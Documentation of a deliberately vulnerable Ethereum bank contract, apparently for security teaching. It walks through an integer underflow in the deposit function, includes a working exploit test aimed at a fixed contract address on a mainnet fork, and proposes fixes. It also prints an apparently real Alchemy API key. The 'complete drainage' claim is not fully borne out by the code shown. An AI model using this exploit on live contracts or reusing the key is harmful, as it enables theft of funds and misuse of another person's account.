# W3BCXIIIBank - Complete Codebase Documentation

## Table of Contents
1. [Project Overview](#project-overview)
2. [Project Structure](#project-structure)
3. [Smart Contract Analysis](#smart-contract-analysis)
4. [Vulnerability Analysis](#vulnerability-analysis)
5. [Test Suite](#test-suite)
6. [Configuration Files](#configuration-files)
7. [Dependencies](#dependencies)
8. [Deployment](#deployment)

---

## Project Overview

**W3BCXIIIBank** is a Hardhat-based Ethereum smart contract project that demonstrates a **vulnerable banking contract with an integer underflow exploit**. The project is designed as an educational example or security demonstration, showcasing a critical vulnerability in Solidity smart contracts.

### Key Characteristics:
- **Framework**: Hardhat (v2.26.3)
- **Solidity Version**: 0.8.18
- **Primary Contract**: W3BCXIIIBank
- **Network**: Ethereum Mainnet Fork (via Alchemy)
- **Purpose**: Security vulnerability demonstration

---

## Project Structure

```
W3BCXIIIBank/
├── contracts/              # Smart contract source files
│   └── Overflow1.sol      # Main vulnerable bank contract
├── test/                  # Test files
│   └── Overflow.ts       # Exploit demonstration test
├── ignition/             # Hardhat Ignition deployment modules
│   └── modules/
│       └── Lock.ts       # Sample deployment module (unused)
├── artifacts/            # Compiled contract artifacts
├── cache/                # Hardhat cache and fork data
├── typechain-types/      # TypeChain type definitions
├── node_modules/         # Dependencies
├── .env                  # Environment variables (API keys)
├── hardhat.config.ts     # Hardhat configuration
├── package.json          # Project dependencies
├── tsconfig.json         # TypeScript configuration
└── README.md             # Basic project information
```

---

## Smart Contract Analysis

### Contract: `W3BCXIIIBank` (Overflow1.sol)

**Location**: `contracts/Overflow1.sol`

#### Contract Purpose
A simple banking contract that allows users to:
- Deposit ETH with optional donation fees
- Withdraw their deposits
- View account balances
- Owner can set fees and transfer ownership

#### State Variables

```solidity
address private owner;                    // Contract owner
mapping(address => uint256) deposits;     // User deposit balances
uint256 constant BASIS_POINTS = 1e4;      // 10,000 (100%)
uint256 public feeBps = 3141;            // Default fee: 31.41%
```

#### Key Functions

##### 1. `constructor()`
```solidity
constructor() payable {
    owner = msg.sender;
    deposits[owner] = type(uint256).max; // Special marker for original owner
}
```
- Sets the deployer as owner
- Marks owner with maximum uint256 value (special privilege marker)

##### 2. `deposit(address receiver, uint256 donationBps)`
```solidity
function deposit(address receiver, uint256 donationBps) external payable {
    uint256 value;
    uint256 fee = _calculateFee(msg.value, donationBps);

    unchecked {
        value = msg.value - fee;  // ⚠️ VULNERABLE TO UNDERFLOW
    }

    deposits[receiver] += value;
}
```
- Accepts ETH deposits
- Calculates fee based on `feeBps` + `donationBps`
- **CRITICAL VULNERABILITY**: Uses `unchecked` arithmetic (see vulnerability section)

##### 3. `withdraw()`
```solidity
function withdraw() external {
    uint256 amount = deposits[msg.sender];
    deposits[msg.sender] = 0;
    (bool success, ) = msg.sender.call{value: amount}("");
    require(success);
}
```
- Follows checks-effects-interactions pattern
- Withdraws caller's full balance

##### 4. `setFee(uint256 _feeBps)` [onlyOwner]
- Allows owner to modify the fee percentage

##### 5. `transferOwnership(address newOwner)` [onlyOwner]
- Transfers ownership to a new address

##### 6. `rescueFunds()`
```solidity
function rescueFunds() external {
    require(deposits[msg.sender] == type(uint256).max); // Only original owner
    (bool success, ) = msg.sender.call{value: address(this).balance}("");
    require(success);
}
```
- Emergency function to rescue all contract funds
- Only accessible by the original owner (marked with max uint256)

##### 7. `viewDeposit(address account)` [view]
- Returns the deposit balance of any account

##### 8. `_calculateFee(uint256 amount, uint256 bonusBps)` [internal]
```solidity
function _calculateFee(uint256 amount, uint256 bonusBps)
    internal view returns (uint256)
{
    unchecked {
        return (amount * (feeBps + bonusBps)) / BASIS_POINTS;
    }
}
```
- Calculates fee as: `(amount * (feeBps + bonusBps)) / 10000`
- Uses unchecked arithmetic for gas optimization

#### Special Functions
- `receive() external payable {}` - Accepts plain ETH transfers
- `fallback() external payable {}` - Catches all other calls

---

## Vulnerability Analysis

### 🚨 CRITICAL: Integer Underflow Vulnerability

**Location**: `contracts/Overflow1.sol:26` in `deposit()` function

#### The Vulnerability

```solidity
function deposit(address receiver, uint256 donationBps) external payable {
    uint256 value;
    uint256 fee = _calculateFee(msg.value, donationBps);

    unchecked {
        value = msg.value - fee;  // ⚠️ INTEGER UNDERFLOW HERE
    }

    deposits[receiver] += value;
}
```

#### How the Exploit Works

1. **Normal Operation**:
   - User deposits 1 ETH with 0 donationBps
   - Fee = 1 ETH * (3141 / 10000) = 0.3141 ETH
   - Value = 1 ETH - 0.3141 ETH = 0.6859 ETH ✅

2. **Exploit Scenario**:
   - Attacker deposits 1 ETH with **20000 donationBps** (200%)
   - Fee = 1 ETH * (3141 + 20000) / 10000 = **2.3141 ETH**
   - Value = 1 ETH - 2.3141 ETH = **negative value** ❌

3. **Underflow Result**:
   - Since the subtraction is in an `unchecked` block, negative results wrap around
   - `value` becomes a massive positive number (near `type(uint256).max`)
   - Attacker's balance gets credited with trillions of ETH worth of tokens!

#### Mathematical Breakdown

```
msg.value = 1 ETH = 1,000,000,000,000,000,000 wei
feeBps = 3,141
donationBps = 20,000

fee = (1 ETH * (3,141 + 20,000)) / 10,000
    = (1 ETH * 23,141) / 10,000
    = 2.3141 ETH

value = 1 ETH - 2.3141 ETH
      = -1.3141 ETH

In unchecked arithmetic:
value = type(uint256).max - 1.3141 ETH + 1
      ≈ 115,792,089,237,316,195,423,570,985,008,687,907,853,269,984,665,640,564,039,457.6859 ETH
```

#### Why It's Possible

1. **Unchecked Arithmetic**: Solidity 0.8+ has automatic overflow/underflow checks, but the `unchecked` block explicitly disables them
2. **No Input Validation**: The contract doesn't validate that `donationBps` is reasonable
3. **Fee Calculation Allows Excess**: Nothing prevents `feeBps + donationBps` from exceeding 10000 (100%)

#### Attack Vector Requirements

- Attacker needs a small amount of ETH to deposit (e.g., 1 ETH)
- Contract must have sufficient balance to pay out the inflated deposit
- Attacker calls `deposit()` with a high `donationBps` value (e.g., 20000)

---

## Test Suite

### File: `test/Overflow.ts`

#### Test: "W3BCXIIIBank Fork Attack"

```typescript
describe("W3BCXIIIBank Fork Attack", function () {
  it("Should allow an attacker to exploit the integer underflow vulnerability", async function () {
    // Setup
    const [_, attacker] = await ethers.getSigners();
    const oneHundredEth = ethers.parseEther("100");
    await network.provider.send("hardhat_setBalance", [
      attacker.address,
      `0x${oneHundredEth.toString(16)}`,
    ]);

    // Connect to the deployed contract
    const w3BCXIIIBank = await ethers.getContractAt(
      "W3BCXIIIBank",
      W3BCXIIIBANK_ADDRESS
    );

    // Fund the contract
    await attacker.sendTransaction({
      to: W3BCXIIIBANK_ADDRESS,
      value: ethers.parseEther("2"),
      maxFeePerGas: 5000000000,
    });

    // Execute the exploit
    const attackDonationBps = 20000;  // 200%
    const depositAmount = ethers.parseEther("1");

    await w3BCXIIIBank
      .connect(attacker)
      .deposit(attacker.address, attackDonationBps, {
        value: depositAmount,
        maxFeePerGas: 5000000000,
      });

    // Verify the exploit worked
    const attackerBalance = await w3BCXIIIBank.viewDeposit(attacker.address);
    expect(attackerBalance).to.be.gt(ethers.parseEther("1000"));
  });
});
```

#### Test Breakdown

1. **Setup Phase**:
   - Gets test signers, uses second account as attacker
   - Sets attacker's balance to 100 ETH using Hardhat's `hardhat_setBalance`

2. **Contract Interaction**:
   - Connects to pre-deployed contract at `0xdf34147707762e0B264abbe9F476f02790B9C12C`
   - Funds the contract with 2 ETH (so it can pay the exploit)

3. **Exploit Execution**:
   - Deposits 1 ETH with 20000 bps (200%) donation
   - This triggers the underflow vulnerability

4. **Verification**:
   - Checks that attacker's balance is > 1000 ETH
   - Demonstrates successful exploitation

#### Running the Test

```bash
npx hardhat test
```

**Expected Result**: Test passes, confirming the vulnerability exists

---

## Configuration Files

### 1. `hardhat.config.ts`

```typescript
import { HardhatUserConfig } from "hardhat/config";
import "@nomicfoundation/hardhat-toolbox";
import "@nomicfoundation/hardhat-network-helpers";
import * as dotenv from "dotenv";

dotenv.config();

const config: HardhatUserConfig = {
  solidity: "0.8.18",
  networks: {
    hardhat: {
      forking: {
        url: `https://eth-mainnet.alchemyapi.io/v2/${process.env.ALCHEMY_API_KEY}`,
        blockNumber: 20000000,
      },
    },
  },
};

export default config;
```

**Key Configuration**:
- **Solidity Version**: 0.8.18
- **Network**: Hardhat local network with Ethereum mainnet fork
- **Fork URL**: Alchemy API endpoint
- **Fork Block**: 20,000,000 (approximately July 2024)

### 2. `.env`

```
ALCHEMY_API_KEY="rKBqgWEYZ2ZQfU0MUkBq7Wzv64IwfVCB"
```

**Contains**:
- Alchemy API key for Ethereum mainnet forking

### 3. `tsconfig.json`

```json
{
  "compilerOptions": {
    "target": "es2020",
    "module": "commonjs",
    "esModuleInterop": true,
    "forceConsistentCasingInFileNames": true,
    "strict": true,
    "skipLibCheck": true,
    "resolveJsonModule": true
  }
}
```

**TypeScript Configuration**:
- Target: ES2020
- Module system: CommonJS
- Strict type checking enabled

### 4. `package.json`

```json
{
  "name": "W3BCXIIIBank",
  "version": "1.0.0",
  "devDependencies": {
    "@nomicfoundation/hardhat-chai-matchers": "^2.1.0",
    "@nomicfoundation/hardhat-ethers": "^3.1.0",
    "@nomicfoundation/hardhat-ignition": "^0.15.13",
    "@nomicfoundation/hardhat-ignition-ethers": "^0.15.14",
    "@nomicfoundation/hardhat-network-helpers": "^1.1.0",
    "@nomicfoundation/hardhat-toolbox": "^6.1.0",
    "@nomicfoundation/hardhat-verify": "^2.1.1",
    "@typechain/ethers-v6": "^0.5.1",
    "@typechain/hardhat": "^9.1.0",
    "@types/chai": "^4.3.20",
    "@types/mocha": "^10.0.10",
    "@types/node": "^24.5.2",
    "chai": "^4.5.0",
    "ethers": "^6.15.0",
    "hardhat": "^2.26.3",
    "hardhat-gas-reporter": "^2.3.0",
    "solidity-coverage": "^0.8.16",
    "ts-node": "^10.9.2",
    "typechain": "^8.3.2",
    "typescript": "^5.9.2"
  },
  "dependencies": {
    "dotenv": "^17.2.2"
  }
}
```

---

## Dependencies

### Development Dependencies

#### Core Hardhat Tools
- **hardhat** (2.26.3): Ethereum development environment
- **@nomicfoundation/hardhat-toolbox** (6.1.0): All-in-one Hardhat plugin bundle
- **@nomicfoundation/hardhat-network-helpers** (1.1.0): Network manipulation utilities
- **@nomicfoundation/hardhat-verify** (2.1.1): Contract verification tools

#### Ethereum Libraries
- **ethers** (6.15.0): Ethereum wallet and contract interaction library
- **@nomicfoundation/hardhat-ethers** (3.1.0): Ethers.js Hardhat integration

#### Testing Tools
- **chai** (4.5.0): Assertion library
- **@nomicfoundation/hardhat-chai-matchers** (2.1.0): Ethereum-specific Chai matchers
- **mocha** (via Hardhat): Test framework
- **@types/mocha** (10.0.10): TypeScript types for Mocha
- **@types/chai** (4.3.20): TypeScript types for Chai

#### TypeScript & Type Generation
- **typescript** (5.9.2): TypeScript compiler
- **ts-node** (10.9.2): TypeScript execution for Node.js
- **typechain** (8.3.2): TypeScript bindings generator for smart contracts
- **@typechain/ethers-v6** (0.5.1): TypeChain plugin for Ethers v6
- **@typechain/hardhat** (9.1.0): TypeChain Hardhat integration
- **@types/node** (24.5.2): Node.js type definitions

#### Deployment & Utilities
- **@nomicfoundation/hardhat-ignition** (0.15.13): Declarative deployment system
- **@nomicfoundation/hardhat-ignition-ethers** (0.15.14): Ignition Ethers integration
- **hardhat-gas-reporter** (2.3.0): Gas usage reporting
- **solidity-coverage** (0.8.16): Code coverage for Solidity

### Production Dependencies
- **dotenv** (17.2.2): Environment variable management

---

## Deployment

### Deployment Configuration

The project includes a sample Hardhat Ignition module (`ignition/modules/Lock.ts`), but this appears to be a template and is not used for the W3BCXIIIBank contract.

### Current Deployment

Based on the test file, there's a reference to a deployed contract:

```typescript
const W3BCXIIIBANK_ADDRESS = "0xdf34147707762e0B264abbe9F476f02790B9C12C";
```

This suggests the contract was previously deployed to:
- **Network**: Ethereum Mainnet Fork (at block 20,000,000)
- **Address**: `0xdf34147707762e0B264abbe9F476f02790B9C12C`

### Deployment Commands

To deploy the contract (not configured in this project):

```bash
# Compile contracts
npx hardhat compile

# Deploy to local network
npx hardhat run scripts/deploy.ts --network localhost

# Deploy to mainnet (if configured)
npx hardhat run scripts/deploy.ts --network mainnet
```

**Note**: No deployment scripts are currently included in this project.

---

## Usage Instructions

### Setup

```bash
# Install dependencies
npm install

# Configure environment
echo 'ALCHEMY_API_KEY="your_key_here"' > .env
```

### Compile Contracts

```bash
npx hardhat compile
```

This generates:
- Contract artifacts in `artifacts/`
- TypeChain type definitions in `typechain-types/`

### Run Tests

```bash
# Run all tests
npx hardhat test

# Run with gas reporting
REPORT_GAS=true npx hardhat test

# Run with coverage
npx hardhat coverage
```

### Start Local Node

```bash
npx hardhat node
```

This starts a local Ethereum node with mainnet fork.

### Interact with Console

```bash
npx hardhat console --network hardhat
```

---

## Security Considerations

### ⚠️ This Contract is Deliberately Vulnerable

This codebase appears to be an **educational security demonstration** showing:

1. **Integer Underflow Vulnerability**: The primary exploit
2. **Unchecked Arithmetic**: Dangerous use of `unchecked` blocks
3. **Lack of Input Validation**: No bounds checking on `donationBps`

### Recommended Fixes

To make this contract secure:

```solidity
function deposit(address receiver, uint256 donationBps) external payable {
    // Add input validation
    require(donationBps <= BASIS_POINTS, "Donation too high");
    require(feeBps + donationBps <= BASIS_POINTS, "Total fee exceeds 100%");

    uint256 fee = _calculateFee(msg.value, donationBps);

    // Remove unchecked block or verify fee <= msg.value
    require(fee <= msg.value, "Fee exceeds deposit");

    uint256 value = msg.value - fee;  // Now safe
    deposits[receiver] += value;
}
```

### Additional Security Issues

1. **Owner Privileges**: Owner can set arbitrary fees (could be 100%+)
2. **No Fee Cap**: `setFee()` has no maximum limit
3. **Centralization**: Single owner controls critical functions

---

## Additional Files

### `.gitignore`

Standard Hardhat/Node.js gitignore (includes node_modules, artifacts, cache, etc.)

### `README.md`

Basic template README with standard Hardhat commands.

---

## Summary

**W3BCXIIIBank** is a Hardhat-based smart contract project demonstrating a critical integer underflow vulnerability. The contract allows users to deposit and withdraw ETH while charging fees, but a flaw in the `deposit()` function's unchecked arithmetic allows attackers to trigger an underflow, crediting themselves with massive balances from tiny deposits.

**Project Type**: Security vulnerability demonstration / Educational
**Vulnerability**: Integer underflow via excessive donation fees
**Impact**: Complete contract drainage
**Status**: Deliberately vulnerable (proof of concept)

This documentation provides a complete understanding of the codebase, its structure, functionality, and the critical security flaw it demonstrates.
